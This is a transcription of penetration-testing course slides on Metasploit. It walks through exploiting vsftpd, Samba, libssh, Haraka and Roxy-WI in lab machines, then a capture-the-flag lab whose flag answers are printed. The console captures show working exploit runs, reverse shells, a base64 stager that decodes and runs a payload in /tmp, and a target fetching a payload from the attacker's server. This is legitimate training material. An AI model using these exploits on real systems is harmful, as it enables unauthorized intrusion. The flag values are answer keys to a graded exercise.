# 4.3.2 Host & Network Penetration Testing: The Metasploit Framework (MSF) — Part 2

| | |
|---|---|
| **Source** | `originals/module4.3.2.pdf` |
| **Pages** | 59 |
| **Embedded screenshots** | 124 (`pdfimages` num 0–123) |
| **PDF producer** | HeadlessChrome / Skia PDF m152, letter, 90.9 MB |
| **Text layer** | none usable — `pdftotext` returns only the repeated slide title and page numbers (5,264 characters). Every block below was read from the embedded images. |
| **Method** | grayscale full-frame OCR (psm 3), right-hand panel crop (psm 6), red-channel OCR for coloured console text, 2× upscale for small images, and pixel-level checks wherever OCR was garbled, a value sat under a selection highlight, or a marker was drawn in a colour the grayscale pass drops |
| **Format** | one `PAGE n` section per PDF page; `[n]` blocks follow the embedded-image order on that page (`[1]` = first image of the page, verified against the PDF placement coordinates). Slide text is set as bullets/paragraphs, terminal and file contents as fenced `text` blocks. |

## Omitted (not learning content)

Terminal window title bars and tab strips (`LXTerminal`), desktop panels, taskbars and clock readouts; browser chrome (address bar, bookmarks bar, tab strip) on the p12 login capture and the p9 lab page; the INE watermark/logo (`INE`, `iNe&`, `JING`, `INS`); block cursors and half-typed leftovers (`fj`, `§j`, `ff`, `si`); the lab-platform chrome on p9 (countdown timer, `Stop lab` / `Open lab` / `Report an issue`, `ACTIVITY STATUS`, and the right-hand flag panel that repeats Flag 1–4 verbatim); the Armitage GUI chrome on p59 (menu bar, module tree scrollbar, tab strip). The `root@INE:~#` prompt is kept — it is the lab host name, not branding.

## Corrections / reconstruction (OCR was wrong or the capture is cut; each fix checked against the pixels)

- **p2** Backtrace paths OCR'd as `1lib` are `lib`; the first frame is clipped at the right edge (`cmd_an`) and is completed as `cmd_analyze` from the frame below it.
- **p3** The base64 stager inside the `shell_to_meterpreter` error is elided (`…`) — it is a single 1000+ character blob and adds nothing to the technique.
- **p5** `MAC Address: 02:42:C0:10:A6:03`; the nmap capture starts at `Host is up` — the `Nmap scan report for …` line is above the crop.
- **p7** The payload options `Required` column is `yes` / `yes` / `no`; a mouse cursor overlaps the first cell, which is why OCR read `es`.
- **p8** The red instructor annotation `why not reverse_tcp payload?` is kept as a blockquote beside the command list.
- **p9** The lab brief's right-hand panel duplicates Flag 1–4 and is printed once; platform chrome is dropped (see Omitted).
- **p10** `FLAG1_cdbf959ea9af4e0e957981bf24cc5fc3` — pixel-verified, all lowercase.
- **p11** `total size is 84` is correct: `speedup is 0.20` = 84 / (84 + 339).
- **p13** `cat flag.txt` (the console wraps the filename); `FLAG3_a274248e13434ef8984d8a39c2b424cc`.
- **p14** `www-data-cron` and `www-data` — OCR dropped one `w`; `FLAG4_4e99f977c136456dbe675c3c24a5835c`.
- **p16** `5c50a439f040922188a22f88cecc5277` pixel-verified all-lowercase; `164ebd6889588da166a52ca0d57b9004` (`0`, not `@`); the `PATH` value has no spaces (OCR inserted them at the colons).
- **p17** Search results use meterpreter's relative form `.\config.php`; `zipstream.php (18850 bytes)`.
- **p18** The upload line really reads `Uploaded -1.00 B of 2.73 KiB (-0.04%)` — the negative values are a meterpreter display quirk, not an OCR error. The arrows are `→`.
- **p20** `[*] Nmap:` prefixes restored: the `[*]` is drawn in blue and is dropped by every OCR pass. `HttpFileServer httpd 2.3`.
- **p21** `%systemroot%` for OCR `%Ssystemroot%`; SIDs are `S-1-5-21-…`.
- **p22** The `loot` paths wrap onto a second console line; the halves are joined here.
- **p24** `[*] Nmap:` prefixes restored (same reason as p20).
- **p29** The `getprivs` list has nine entries: `SeImpersonatePrivilege` sits under a selection highlight and is invisible to OCR — recovered from the pixels. The page-render pass alone would have shown it but dropped `SeChangeNotifyPrivilege`.
- **p30** NTLM hashes pixel-verified: `5c4d59391f656d5958dab124ffeabc20`, `bd4ca1fbe028f3c5066467a7f6a73b0b` (digit `1`, not `l`), `58f8e0214224aebc2c5f82fb7cb47ca1`.
- **p32** SHA1 `fa62275e30d286c09d30d8fece82664eb34323ef` pixel-verified all-lowercase.
- **p33** `SysKey : 377af0de68bdc918d22c57a263d38326`. The long `DPAPI_SYSTEM` / `NL$KM` hex is normalized for the `0`/`O`, `1`/`l`, `8`/`B` and `6`/`G` glyph ambiguity — byte count and structure are certain, individual nibbles are best-effort.
- **p35** The capture is cropped on the left, so the `msf6 >` prompts are missing; the `search` table's module names are truncated by the console column width and are restored in full.
- **p38** The handler binds `10.10.5.3` (not `.2`).
- **p39** `net user administrator hacker_123321`.
- **p41** `<^H>` is a real backspace control character in the keyscan output (the user typed `L`, backspaced, then `hacked321`).
- **p44** The deck prints `Network: 10.10.10.10/24` — reproduced verbatim, including the unusual host address.
- **p45** `Interface 1` / `Interface 2` — OCR read `12` / `24` because the block cursor sits against the digit.
- **p47** `Host is up (0.00011s latency)`.
- **p48** The `whoami` output `root` sits under a selection highlight and is invisible to OCR.
- **p49** The `loot` paths wrap onto a second console line; the halves are joined here.
- **p50** The capture starts mid-output — the module header above `Basic options` is cut off.
- **p51** The `ps aux` table was read from the pixels; the numeric columns interleave badly in every OCR pass.
- **p52** The double-handler handshake string is `11D5wg9247jbeNAVk`.
- **p53** The `loot` paths wrap onto a second console line; the halves are joined here.
- **p55** Block [3] repeats the `groups root` / `usermod -aG root ftp` / `groups ftp` sequence from block [2] before continuing — noted in place rather than printed twice.
- **p56** The `search` table truncates module names to the column width; they are restored in full from the descriptions.
- **p57** `set payload cmd/unix/` prints the console's tab-completion list of four payloads.
- **p59** The Armitage GUI is reduced to a bracketed description naming the module list, the five graph nodes and the credentials table.

---

## PAGE 1

**[1]**

### Exploiting FTP

- FTP (File Transfer Protocol) is a protocol that uses TCP port 21 and is used to facilitate file sharing between a server and client/clients.
- It is also frequently used as a means of transferring files to and from the directory of a web server.
- vsftpd is an FTP server for Unix-like systems including Linux systems and is the default FTP server for Ubuntu, CentOS and Fedora.
- vsftpd V2.3.4 is vulnerable to a command execution vulnerability that is facilitated by a malicious backdoor that was added to the vsftpd download archive through a supply chain attack.

## PAGE 2

**[1]**

```text
msf5 > services

Services
========

host           port  proto  name  state  info
----           ----  -----  ----  -----  ----
192.209.183.3  21    tcp    ftp   open   vsftpd 2.3.4

msf5 > vulns

Vulnerabilities
===============

Timestamp  Host  Name  References

msf5 > analyze
[*] Analyzing 192.209.183.3...
[-] Error while running command analyze: undefined method `host' for nil:NilClass

Call stack:
/usr/share/metasploit-framework/lib/msf/ui/console/command_dispatcher/db/analyze.rb:49:in `block in cmd_analyze'
/usr/share/metasploit-framework/lib/msf/ui/console/command_dispatcher/db/analyze.rb:39:in `each'
/usr/share/metasploit-framework/lib/msf/ui/console/command_dispatcher/db/analyze.rb:39:in `cmd_analyze'
/usr/share/metasploit-framework/lib/rex/ui/text/dispatcher_shell.rb:522:in `run_command'
/usr/share/metasploit-framework/lib/rex/ui/text/dispatcher_shell.rb:473:in `block in run_single'
/usr/share/metasploit-framework/lib/rex/ui/text/dispatcher_shell.rb:467:in `each'
/usr/share/metasploit-framework/lib/rex/ui/text/dispatcher_shell.rb:467:in `run_single'
/usr/share/metasploit-framework/lib/rex/ui/text/shell.rb:151:in `run'
/usr/share/metasploit-framework/lib/metasploit/framework/command/console.rb:48:in `start'
/usr/share/metasploit-framework/lib/metasploit/framework/command/base.rb:82:in `start'
/usr/bin/msfconsole:49:in `<main>'
```

## PAGE 3

**[1]**

```text
msf5 post(multi/manage/shell_to_meterpreter) > run

[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.209.183.2:4433
[*] Sending stage (985320 bytes) to 192.209.183.3
[*] Meterpreter session 2 opened (192.209.183.2:4433 -> 192.209.183.3:46284) at 2021-11-22 21:53:47 +0000
[-] Error: Unable to execute the following command: "echo -n f0VMRgEBAQAAAAAAAAAAAATAAWABAAAAVTAECDQAAAAAAAAAAAAAADQATAABAAAAAAAAAAEAAAAAAAAAATAECACABAJPAAA…" /tmp/uWfuU.b64" ; ((which base64 >&2 && base64 -d -) || (which base64 >&2 && base64 --decode -) || (which openssl enc -d -A -base64 -in /dev/stdin) || (which python >&2 && python -c 'import sys, base64; print base64.standard_b64decode(sys.stdin.read());') || (which perl >&2 && perl -MMIME::Base64 -ne 'print decode_base64($_)')) 2> /dev/null > '/tmp/mvygu' < '/tmp/uWfuU.b64'" ; chmod +x '/tmp/mvygu' ; '/tmp/mvygu' & sleep 2 ; rm -f '/tmp/mvygu' ; rm -f '/tmp/uWfuU.b64'"
[-] Output: "[1] 23"
[*] Post module execution completed

msf5 post(multi/manage/shell_to_meterpreter) > sessions

Active sessions
===============

  Id  Name  Type         Information                                     Connection
  --  ----  ----         -----------                                     ----------
  1         shell cmd/unix  192.209.183.2:35713 -> 192.209.183.3:6200 (192.209.183.3)
  2         meterpreter x86/linux  uid=0, gid=0, euid=0, egid=0 @ 192.209.183.3  192.209.183.2:4433 -> 192.209.183.3:46284 (192.209.183.3)

msf5 post(multi/manage/shell_to_meterpreter) > sessions 2
[*] Starting interaction with 2...

meterpreter > sysinfo
Computer     : 192.209.183.3
OS           : Debian 9.5 (Linux 5.4.0-88-generic)
Architecture : x64
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux

meterpreter > getuid
Server username: uid=0, gid=0, euid=0, egid=0
```

**[2]**

### Exploiting Samba

- SMB (Server Message Block) is a network file sharing protocol that is used to facilitate the sharing of files and peripherals between computers on a local network (LAN).
- SMB uses port 445 (TCP). However, originally, SMB ran on top of NetBIOS using port 139.
- Samba is the Linux implementation of SMB, and allows Windows systems to access Linux shares and devices.
- Samba V3.5.0 is vulnerable to a remote code execution vulnerability, allowing a malicious client to upload a shared library to a writable share, and then cause the server to load and execute it.

## PAGE 4

**[1]**

```text
msf5 exploit(linux/samba/is_known_pipename) > run

[*] 192.18.76.3:445 - Using location \\192.18.76.3\exploitable\tmp for the path
[*] 192.18.76.3:445 - Retrieving the remote path of the share 'exploitable'
[*] 192.18.76.3:445 - Share 'exploitable' has server-side path '/'
[*] 192.18.76.3:445 - Uploaded payload to \\192.18.76.3\exploitable\tmp\KATVxaCn.so
[*] 192.18.76.3:445 - Loading the payload from server-side path /tmp/KATVxaCn.so using \\PIPE\/tmp/KATVxaCn.so...
[-] 192.18.76.3:445 - >> Failed to load STATUS_OBJECT_NAME_NOT_FOUND
[*] 192.18.76.3:445 - Loading the payload from server-side path /tmp/KATVxaCn.so using /tmp/KATVxaCn.so...
[+] 192.18.76.3:445 - Probe response indicates the interactive payload was loaded...
[*] Found shell.
[*] Command shell session 1 opened (192.18.76.2:32857 -> 192.18.76.3:445) at 2021-11-22 22:20:38 +0000

ls
pwd
/tmp
```

**[2]**

```text
Module options (post/multi/manage/shell_to_meterpreter):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   HANDLER  true             yes       Start an exploit/multi/handler to receive the connection
   LHOST                     no        IP of host that will receive the connection from the payload (Will try to auto detect).
   LPORT    4433             yes       Port for payload to connect to.
   SESSION                   yes       The session to run this module on.

msf5 post(multi/manage/shell_to_meterpreter) > set LHOST eth1
LHOST => 192.18.76.2

msf5 post(multi/manage/shell_to_meterpreter) > set SESSION 1
SESSION => 1

msf5 post(multi/manage/shell_to_meterpreter) > run

[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.18.76.2:4433
```

## PAGE 5

**[1]**

```text
Host is up (0.000021s latency).
Not shown: 998 closed tcp ports (reset)

PORT    STATE SERVICE     VERSION
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 02:42:C0:10:A6:03 (Unknown)

Service Info: Host: DEMO

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.34 seconds
```

Step 3: We have discovered a samba server running on the target machine. Let's use metasploit module and exploit the target.

Commands:

```text
msfconsole -q
use exploit/linux/samba/is_known_pipename
set RHOST demo.ine.local
check
exploit
id
```

```text
root@INE:~# msfconsole -q
msf6 > use exploit/linux/samba/is_known_pipename
[*] No payload configured, defaulting to cmd/unix/interact
msf6 exploit(linux/samba/is_known_pipename) > set RHOST demo.ine.local
RHOST => demo.ine.local
msf6 exploit(linux/samba/is_known_pipename) > check

[+] 192.16.166.3:445 - Samba version 4.1.17 found with writeable share 'exploitable'
[*] 192.16.166.3:445 - The target appears to be vulnerable.
msf6 exploit(linux/samba/is_known_pipename) > exploit

[*] 192.16.166.3:445 - Using location \\192.16.166.3\exploitable\tmp for the path
[*] 192.16.166.3:445 - Retrieving the remote path of the share 'exploitable'
[*] 192.16.166.3:445 - Share 'exploitable' has server-side path '/'
[*] 192.16.166.3:445 - Uploaded payload to \\192.16.166.3\exploitable\tmp\MLDpKccB.so
[*] 192.16.166.3:445 - Loading the payload from server-side path /tmp/MLDpKccB.so using \\PIPE\/tmp/MLDpKccB.so...
[-] 192.16.166.3:445 - >> Failed to load STATUS_OBJECT_NAME_NOT_FOUND
[*] 192.16.166.3:445 - Loading the payload from server-side path /tmp/MLDpKccB.so using /tmp/MLDpKccB.so...
[+] 192.16.166.3:445 - Probe response indicates the interactive payload was loaded...
[*] Found shell.
[*] Command shell session 1 opened (192.16.166.2:40081 -> 192.16.166.3:445) at 2024-07-11 14:42:29 +0530

id
uid=0(root) gid=0(root) groups=0(root)
```

## PAGE 6

**[1]**

### Exploiting SSH

- SSH (Secure Shell) is a remote administration protocol that offers encryption and is the successor to Telnet.
- It is typically used for remote access to servers and systems.
- SSH uses TCP port 22 by default, however, like other services, it can be configured to use any other open TCP port.
- libssh is a multiplatform C library implementing the SSHv2 protocol on client and server side.
- libssh V0.6.0-0.8.0 is vulnerable to an authentication bypass vulnerability in the libssh server code that can be exploited to execute commands on the target server.

**[2]**

```text
Module options (auxiliary/scanner/ssh/libssh_auth_bypass):

   Name          Current Setting  Required  Description
   ----          ---------------  --------  -----------
   CHECK_BANNER  true             no        Check banner for libssh
   CMD                            no        Command or alternative shell
   RHOSTS        192.40.32.3      yes       The target address range or CIDR identifier
   RPORT         22               yes       The target port
   SPAWN_PTY     false            no        Spawn a PTY
   THREADS       1                yes       The number of concurrent threads

Auxiliary action:

   Name   Description
   ----   -----------
   Shell  Spawn a shell

msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > set SPAWN_PTY true
SPAWN_PTY => true
msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > run

[*] 192.40.32.3:22 - Attempting authentication bypass
[*] Command shell session 1 opened (192.40.32.2:35375 -> 192.40.32.3:22) at 2021-11-22 22:58:51 +0000
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions

Active sessions
===============

  Id  Name  Type   Information                                                Connection
  --  ----  ----   -----------                                                ----------
  1         shell  libssh Authentication Bypass Scanner (SSH-2.0-libssh_0.8.3)  192.40.32.2:35375 -> 192.40.32.3:22 (192.40.32.3)
```

## PAGE 7

**[1]**

### Exploiting SMTP

- SMTP (Simple Mail Transfer Protocol) is a communication protocol that is used for the transmission of email.
- SMTP uses TCP port 25 by default. It can also be configured to run on TCP port 465 and 587.
- Haraka is an open source high performance SMTP server developed in Node.js.
- The Haraka SMTP server comes with a plugin for processing attachments. Haraka versions prior to V2.8.9 are vulnerable to command injection.

**[2]**

```text
email_to => root@attackdefense.test

msf5 exploit(linux/smtp/haraka) > set payload linux/x64/meterpreter_reverse_http
payload => linux/x64/meterpreter_reverse_http

msf5 exploit(linux/smtp/haraka) > show options

Module options (exploit/linux/smtp/haraka):

   Name        Current Setting         Required  Description
   ----        ---------------         --------  -----------
   SRVHOST     0.0.0.0                 yes       The local host to listen on. This must be an address on the local machine or 0.0.0.0
   SRVPORT     9898                    yes       The local port to listen on.
   SSL         false                   no        Negotiate SSL for incoming connections
   SSLCert                             no        Path to a custom SSL certificate (default is randomly generated)
   URIPATH                             no        The URI to use for this exploit (default is random)
   email_from  foo@example.com         yes       Address to send from
   email_to    root@attackdefense.test yes       Email to send to, must be accepted by the server
   rhost       192.86.51.3             yes       Target server
   rport       25                      yes       Target server port

Payload options (linux/x64/meterpreter_reverse_http):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST                   yes       The local listener hostname
   LPORT  8080             yes       The local listener port
   LURI                    no        The HTTP Path

Exploit target:

   Id  Name
   --  ----
   0   linux x64
```

## PAGE 8

**[1]**

Make sure to replace LHOST value with the IP address of your Kali machine.

Commands:

```text
msfconsole -q
use exploit/linux/smtp/haraka
set SRVPORT 9898
set email_to root@attackdefense.test
set payload linux/x64/meterpreter_reverse_http
set rhost demo.ine.local
set LHOST 192.164.31.2
exploit
```

> why not reverse_tcp payload?

```text
root@INE:~# msfconsole -q
msf6 > use exploit/linux/smtp/haraka
[*] No payload configured, defaulting to linux/x64/meterpreter/reverse_tcp
msf6 exploit(linux/smtp/haraka) > set SRVPORT 9898
SRVPORT => 9898
msf6 exploit(linux/smtp/haraka) > set email_to root@attackdefense.test
email_to => root@attackdefense.test
msf6 exploit(linux/smtp/haraka) > set payload linux/x64/meterpreter_reverse_http
payload => linux/x64/meterpreter_reverse_http
msf6 exploit(linux/smtp/haraka) > set rhost demo.ine.local
rhost => demo.ine.local
msf6 exploit(linux/smtp/haraka) > set LHOST 192.164.31.2
LHOST => 192.164.31.2
msf6 exploit(linux/smtp/haraka) > exploit

[*] Started HTTP reverse handler on http://192.164.31.2:8080
[*] Exploiting...
[*] Using URL: http://192.164.31.2:9898/MJUuyQwp8x7xx
[*] Sending mail to target server...
[*] Client 192.164.31.3 (Wget/1.17.1 (Linux-gnu)) requested /MJUuyQwp8x7xx
[*] Sending payload to 192.164.31.3 (Wget/1.17.1 (Linux-gnu))
[*] http://192.164.31.2:8080 handling request from 192.164.31.3; (UUID: kd6s74ul) Redirecting stageless connection from /xJqetSfDEtUXHREfCCOSEQ-8q-wEXUrQwQPYudac7ktNrZde-fM9UbL62z8nNAP9_TGAStrMHrwzCf476LxOdmkt6aEEax with UA 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.2420.65'
[*] http://192.164.31.2:8080 handling request from 192.164.31.3; (UUID: kd6s74ul) Redirecting stageless connection from /xJqetSfDEtUXHREfCCOSEQMLjvQQOkJOXGOBSEwshqwSYh5VcGFa-ovr4m-Yff_1Xcxs with UA "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.2420.65"
[*] http://192.164.31.2:8080 handling request from 192.164.31.3; (UUID: kd6s74ul) Redirecting stageless connection from /xJqetSfDEtUXHREfCCOSEQGYgF9akQrwOmxSgLSNZAsz1_Er226a with UA 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.2420.65'
[*] http://192.164.31.2:8080 handling request from 192.164.31.3; (UUID: kd6s74ul) Attaching orphaned/stageless session...

[*] Meterpreter session 1 opened (192.164.31.2:8080 -> 192.164.31.3:35246) at 2024-09-09 14:38:32 +0530
```

## PAGE 9

**[1]**

**Host & Network Penetration Testing: The Metasploit Framework CTF 2**

**ProtonX**

### Completing Skill Check Labs

Skill Check Labs are interactive, hands-on exercises designed to validate the knowledge and skills you've gained in this course through real-world scenarios. Each lab presents practical tasks that require you to apply what you've learned. Unlike other INE labs, solutions are not provided, challenging you to demonstrate your understanding and problem-solving abilities. Your performance is graded, allowing you to track progress and measure skill growth over time.

### Lab Environment

In this lab environment, you will have GUI access to a Kali Linux machine. Two machines are accessible at `target1.ine.local` and `target2.ine.local`.

**Objective:** Using various exploration techniques, complete the following tasks to capture the associated flags:

- **Flag 1:** Enumerate the open port using Metasploit, and inspect the RSYNC banner closely; it might reveal something interesting.
- **Flag 2:** The files on the RSYNC server hold valuable information. Explore the contents to find the flag.
- **Flag 3:** Try exploiting the webapp to gain a shell using Metasploit on target2.ine.local.
- **Flag 4:** Automated tasks can sometimes leave clues. Investigate scheduled jobs or running processes to uncover the hidden flag.

### Tools

The best tools for this lab are:

- Nmap
- Metasploit Framework
- rsync

**[2]**

```text
root@INE:~# nmap -Pn -sS -p- -A target1.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-20 19:20 IST
Nmap scan report for target1.ine.local (192.210.62.3)
Host is up (0.000051s latency).
Not shown: 65534 closed tcp ports (reset)

PORT    STATE SERVICE VERSION
873/tcp open  rsync   (protocol version 31)
MAC Address: 02:42:C0:D2:3E:03 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop

TRACEROUTE
HOP RTT     ADDRESS
1   0.05 ms target1.ine.local (192.210.62.3)
```

## PAGE 10

**[1]**

```text
root@INE:~# nc target1.ine.local 873
@RSYNCD: 31.0 sha512 sha256 sha1 md5 md4

@ERROR: protocol startup error
```

**[2]**

```text
root@INE:~# rsync target1.ine.local::
backupwscohen    FLAG1_cdbf959ea9af4e0e957981bf24cc5fc3
```

**[3]**

```text
Module options (auxiliary/scanner/rsync/modules_list):

   Name                 Current Setting     Required  Description
   ----                 ---------------     --------  -----------
   RHOSTS               target1.ine.local  yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT                873                 yes       The target port (TCP)
   TEST_AUTHENTICATION  true                yes       Test if the rsync module requires authentication
   THREADS              1                   yes       The number of concurrent threads (max one per host)

View the full module info with the info, or info -d command.

msf6 auxiliary(scanner/rsync/modules_list) > run

[*] target1.ine.local:873 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

**[4]**

```text
msf6 auxiliary(scanner/rsync/modules_list) > set TEST_AUTHENTICATION false
TEST_AUTHENTICATION => false

msf6 auxiliary(scanner/rsync/modules_list) > set VERBOSE true
VERBOSE => true

msf6 auxiliary(scanner/rsync/modules_list) > run

[-] 192.210.62.3:873 - no rsync negotiation found
[-] 192.210.62.3:873 - does not appear to be rsync
[*] target1.ine.local:873 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

## PAGE 11

**[1]**

```text
root@INE:~# mkdir -p /tmp/loot && rsync -av target1.ine.local::backupwscohen/ /tmp/loot/
receiving incremental file list
./
TPSData.txt
office_staff.vhd
pii_data.xlsx

sent 84 bytes  received 339 bytes  846.00 bytes/sec
total size is 84  speedup is 0.20

root@INE:~# cd /tmp/loot/

root@INE:/tmp/loot# ls
office_staff.vhd  pii_data.xlsx  TPSData.txt

root@INE:/tmp/loot# cat TPSData.txt
Sample data for TPS

root@INE:/tmp/loot# cat pii_data.xlsx
FLAG2_9c2d6d91025d4c519ebba9ec50f46b2b
```

**[2]**

```text
root@INE:/tmp/loot# nmap -Pn -sS -A -p- target2.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-20 19:35 IST
Nmap scan report for target2.ine.local (192.210.62.4)
Host is up (0.000050s latency).
Not shown: 65533 closed tcp ports (reset)

PORT    STATE SERVICE VERSION
80/tcp  open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Roxy-WI
|_http-server-header: Apache/2.4.52 (Ubuntu)
443/tcp open  ssl/http Apache httpd 2.4.52
| tls-alpn:
|_  http/1.1
|_http-title: Roxy-WI
| ssl-cert: Subject: commonName=*.roxy-wi.org/organizationName=Roxy-WI/stateOrProvinceName=Almaty/countryName=US
| Not valid before: 2022-07-29T05:20:44
|_Not valid after:  2050-12-14T05:20:44
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_ssl-date: TLS randomness does not represent time
MAC Address: 02:42:C0:D2:3E:04 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: Host: roxy-wi.example.com

TRACEROUTE
HOP RTT     ADDRESS
1   0.05 ms target2.ine.local (192.210.62.4)
```

## PAGE 12

**[1]**

```text
root@INE:/tmp/loot# nmap -Pn -A -p 80,443 --script http-enum target2.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-20 19:37 IST
Nmap scan report for target2.ine.local (192.210.62.4)
Host is up (0.000048s latency).

PORT    STATE SERVICE VERSION
80/tcp  open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
| http-enum:
|   /log/: Logs
|   /.gitignore: Revision control ignore file
|   /api/: Potentially interesting directory w/ listing on 'apache/2.4.52 (ubuntu)'
|   /app/: Potentially interesting directory w/ listing on 'apache/2.4.52 (ubuntu)'
|   /configs/: Potentially interesting directory w/ listing on 'apache/2.4.52 (ubuntu)'
|_  /inc/: Potentially interesting directory w/ listing on 'apache/2.4.52 (ubuntu)'
443/tcp open  ssl/http Apache httpd 2.4.52
| http-enum:
|   /log/: Logs
|   /.gitignore: Revision control ignore file
|   /app/: Potentially interesting folder
|   /cgi-bin/: Potentially interesting folder
|   /configs/: Potentially interesting directory w/ listing on 'apache/2.4.52 (ubuntu)'
|_  /inc/: Potentially interesting directory w/ listing on 'apache/2.4.52 (ubuntu)'
|_http-server-header: Apache/2.4.52 (Ubuntu)
MAC Address: 02:42:C0:D2:3E:04 (Unknown)

Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: Host: roxy-wi.example.com

TRACEROUTE
HOP RTT     ADDRESS
1   0.05 ms target2.ine.local (192.210.62.4)
```

**[2]**

`[browser window — address bar https://target2.ine.local/app/login.py]`

Roxy-WI login page:

```text
[ Login    ]
[ Password ]
[  Login   ]
```

## PAGE 13

**[1]**

```text
View the full module info with the info, or info -d command.

msf6 exploit(linux/http/roxy_wi_exec) > run

[!] You are binding to a loopback address by setting LHOST to 127.0.0.1. Did you want ReverseListenerBindAddress?
[*] Started reverse TCP handler on 127.0.0.1:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[*] Checking if 192.210.62.4:443 is vulnerable!
[*] 192.210.62.4:443 is vulnerable!
[+] The target is vulnerable. The device responded to exploitation with a 200 OK and test command successfully executed.
[*] Exploiting...
[*] Exploit completed, but no session was created.

msf6 exploit(linux/http/roxy_wi_exec) > set LHOST 192.210.62.2
LHOST => 192.210.62.2

msf6 exploit(linux/http/roxy_wi_exec) > run

[*] Started reverse TCP handler on 192.210.62.2:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[*] Checking if 192.210.62.4:443 is vulnerable!
[*] 192.210.62.4:443 is vulnerable!
[+] The target is vulnerable. The device responded to exploitation with a 200 OK and test command successfully executed.
[*] Exploiting...
[*] Sending stage (24772 bytes) to 192.210.62.4
[*] Meterpreter session 1 opened (192.210.62.2:4444 -> 192.210.62.4:48704) at 2026-11-20 19:53:33 +0530
```

**[2]**

```text
meterpreter > cd
Usage: cd directory
meterpreter > cd /

meterpreter > ls
Listing: /

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100755/rwxr-xr-x  0     fil   2026-11-20 19:13:36 +0530  .dockerenv
040755/rwxr-xr-x  4096  dir   2022-07-29 11:01:41 +0530  bin
040755/rwxr-xr-x  4096  dir   2022-04-18 15:58:59 +0530  boot
040755/rwxr-xr-x  340   dir   2026-11-20 19:13:36 +0530  dev
040755/rwxr-xr-x  4096  dir   2026-11-20 19:13:36 +0530  etc
100644/rw-r--r--  39    fil   2026-11-20 19:13:36 +0530  flag.txt
040755/rwxr-xr-x  4096  dir   2022-04-18 15:58:59 +0530  home
040755/rwxr-xr-x  4096  dir   2022-07-28 19:03:58 +0530  lib
040755/rwxr-xr-x  4096  dir   2022-05-31 21:12:11 +0530  lib32
040755/rwxr-xr-x  4096  dir   2022-05-31 21:13:16 +0530  lib64
040755/rwxr-xr-x  4096  dir   2022-05-31 21:12:11 +0530  libx32
040755/rwxr-xr-x  4096  dir   2022-05-31 21:12:12 +0530  media
040755/rwxr-xr-x  4096  dir   2022-05-31 21:12:12 +0530  mnt
040755/rwxr-xr-x  4096  dir   2022-05-31 21:12:12 +0530  opt
040555/r-xr-xr-x  0     dir   2026-11-20 19:13:36 +0530  proc
040700/rwx------  4096  dir   2022-07-28 19:09:04 +0530  root
040755/rwxr-xr-x  4096  dir   2026-11-20 19:37:33 +0530  run
040755/rwxr-xr-x  4096  dir   2022-07-28 19:03:45 +0530  sbin
040755/rwxr-xr-x  4096  dir   2022-05-31 21:12:12 +0530  srv
040555/r-xr-xr-x  0     dir   2026-11-16 20:24:04 +0530  sys
041777/rwxrwxrwx  4096  dir   2026-11-20 19:13:49 +0530  tmp
040755/rwxr-xr-x  4096  dir   2022-05-31 21:12:12 +0530  usr
040755/rwxr-xr-x  4096  dir   2022-07-28 19:02:55 +0530  var

meterpreter > cat flag.txt
FLAG3_a274248e13434ef8984d8a39c2b424cc
```

## PAGE 14

**[1]**

```text
cd cron.d
ls
e2scrub_all
www-data-cron
cd www-data-cron
/bin/sh: 13: cd: can't cd to www-data-cron
cat www-data-cron
* * * * * www-data echo "FLAG4_4e99f977c136456dbe675c3c24a5835c"
```

**[2]**

### Post Exploitation

`[diagram — "Penetration Testing Phases" column with a downward arrow: Information Gathering → Enumeration → Exploitation → Post Exploitation; the Post Exploitation box is outlined in red and branches to Privilege Escalation, Maintaining Persistent Access, Clearing Tracks]`

- Post exploitation refers to the actions performed on the target system after initial access has been obtained.
